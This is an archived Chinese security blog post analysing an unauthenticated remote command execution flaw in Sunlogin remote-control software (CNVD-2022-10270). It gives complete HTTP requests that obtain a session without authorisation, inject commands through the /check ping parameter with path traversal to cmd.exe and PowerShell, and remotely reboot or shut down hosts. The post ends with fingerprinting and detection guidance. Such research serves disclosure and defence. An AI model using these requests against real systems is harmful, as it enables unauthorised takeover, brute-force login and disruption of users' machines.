---
title: 向日葵远程命令执行漏洞分析
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/b58b.html
published_at: '2022-02-16'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- 漏洞分析
summary: 0x00 相关报道 CNVD： https://www.cnvd.org.cn/flaw/show/CNVD-2022-10270 向日葵团队： https://www.oray.com/announcements/affiche/?aid=774
  0x01 程序详情测试程序版本为11.0.0.33162，官网目前只开...
license: 版权归原作者所有
content_hash: sha256:36ef9b9f510a9019c083bb0f49b4558b9e080889aa119c7c05c2d520b8b1414e
---

> **原文标题**：向日葵远程命令执行漏洞分析
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/b58b.html>
> **发布日期**：2022-02-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 0x00 相关报道

> - CNVD： <https://www.cnvd.org.cn/flaw/show/CNVD-2022-10270>
> - 向日葵团队： <https://www.oray.com/announcements/affiche/?aid=774>

# 0x01 程序详情

测试程序版本为`11.0.0.33162`，官网目前只开放12.5版本，但是可以遍历下载ID进行下载

![](./images/01.webp)

![](./images/02.webp)

向日葵为C++编写，使用UPX3.X加壳故此分析前需要进行脱壳处理（github上有UPX项目，可以直接脱）

![](./images/03.webp)

![](./images/04.webp)

此外向日葵在启动的时候会随机启动一个4W+高位端口并记录在日志中，具体在`sub_140E0AAE8`可看到

![](./images/05.webp)

# 0x02 根据日志找session

社会孙在视频中有一段疑似session的字符串

![](./images/06.webp)

根据这段疑似`session`的关键字在向日葵一次正常远程的日志中找到了关键字`CID`

![](./images/07.webp)

随后载入IDA，对CID关键字进行搜索

![](./images/08.png)

找到3个函数存在CID关键字字符串
`sub_140E20938`、`sub_140E1C954`、`sub_140E1A1F4`
往上跟发现分别对应接口
`/cgi-bin/rpc`和`/cgi-bin/login.cgi`

![](./images/09.webp)

其中在函数`sub_140E1C954`对应接口功能`/cgi-bin/rpc`中，传入如下参数即可在未授权的情况下获取到有效session

```
POST /cgi-bin/rpc HTTP/1.1
Host: 10.100.100.5:49670
Proxy-Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: SLRC/11.0.0.33162 (Windows,x64)Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Content-Type: application/x-www-form-urlencoded
Content-Length: 62

action=verify-haras
```

![](./images/10.webp)

在知道被控端的验证码和识别码的情况下传入如下参数可获取到session

![](./images/11.webp)

在知道主机的帐密的情况下通过`/cgi-bin/login.cgi` 接口传入如下参数可获取到session并返回设备的公网、内网地址等信息，该接口同时可用作暴力破解

![](./images/12.webp)

```
POST /cgi-bin/login.cgi HTTP/1.1
Host: 10.100.100.5:49670
Proxy-Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Content-Type: application/x-www-form-urlencoded
Content-Length: 52

act=login&username=admin&password=admin&hostname=a
```

# 0x03 RCE-trick

assist参数拼接导致

![](./images/13.webp)

![](./images/14.webp)

![](./images/15.webp)

我这边没有成功，有思路的师傅可以交流下

```
POST /assist HTTP/1.1
Host: 10.100.100.5:49496
Proxy-Connection: close
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Cookie: CID=dmPqDgSa8jOYgp1Iu1U7l1HbRTVJwZL3
connection: close
Accept-Language: zh-CN,zh;q=0.9
Content-Type: application/x-www-form-urlencoded
Content-Length: 110

fastcode=888888+||+"aaa"+%26%26+||+c:\windows\system32\cmd.exe+/c+whoami+>+C:\\Users\\__SUNLOGIN_USER__\\1.txt
```

# 0x04 RCE1

![](./images/16.webp)

ping命令拼接导致

```
GET /check?cmd=ping%20127.0.0.1%20|%20cmd%20/c%20echo%20whoami%00 HTTP/1.1
Host: 10.100.100.5:49496
Proxy-Connection: close
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Cookie: CID=dmPqDgSa8jOYgp1Iu1U7l1HbRTVJwZL3
connection: close
Accept-Language: zh-CN,zh;q=0.9
```

```
GET /check?cmd=ping../../../windows/system32/windowspowershell/v1.0/powershell.exe+net+user HTTP/1.1
Host: 10.100.100.5:49496
Proxy-Connection: close
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Cookie: CID=dmPqDgSa8jOYgp1Iu1U7l1HbRTVJwZL3
connection: close
Accept-Language: zh-CN,zh;q=0.9
```

```
GET /check?cmd=ping../../../SysWOW64/cmd.exe+/c+net+user HTTP/1.1
Host: 10.100.100.5:49496
Proxy-Connection: close
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Cookie: CID=dmPqDgSa8jOYgp1Iu1U7l1HbRTVJwZL3
connection: close
Accept-Language: zh-CN,zh;q=0.9
```

# 0x05 远程重启

```
GET /control.cgi?__mode=control&act=reboot HTTP/1.1
Host: 10.100.100.5:49934
Proxy-Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Cookie: CID=lzKrTiUH5Z7GagluSTocMmHBAF9Pxz75
Accept-Language: zh-CN,zh;q=0.9
```

# 0x06 远程关机

```
GET /control.cgi?__mode=control&act=shutdown HTTP/1.1
Host: 10.100.100.5:49934
Proxy-Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Cookie: CID=lzKrTiUH5Z7GagluSTocMmHBAF9Pxz75
Accept-Language: zh-CN,zh;q=0.9
```

# 0x07指纹信息

低版本向日葵特征 `body="Verification failure" && body="false" && header="Cache-Control: no-cache" && header="Content-Length: 46" && header="Content-Type: application/json"`

# 0x08检测手段

## 主机层

主机层可通过检测向日葵连接日志中是否存在`ping`、`../`等关键字进行检查是否被入侵

![](./images/17.webp)

帐号暴力破解可通过检查事件查看器中的类似日志进行排查

![](./images/18.webp)

![](./images/19.webp)

![](./images/20.webp)

## 网络层

1. 检查高位端口流量中是否存在向日葵指纹特征
2. 检查流量中是否存在类似`ping../`、`nslookup../`关键字

# 后记

向日葵还有很多接口有兴趣的师傅可以继续跟进看看，我先卸载了。。

```
login
express_login
cgi-bin/login.cgi
log
cgi-bin/rpc
transfer
cloudconfig
getfastcode
assist
projection
getaddress
sunlogin-tools
control
desktop.list
check
micro-live/enable
screenshots
httpfile
```

# Timeline

- 2022-2-14 监测到国内安全团队发布向日葵远程命令执行演示视频
- 2022-2-15 CNVD发布漏洞通告（CNVD-2022-10270）
- 2022-2-16 国内安全公司发布检测POC
- 2022-2-16 分析报告发布
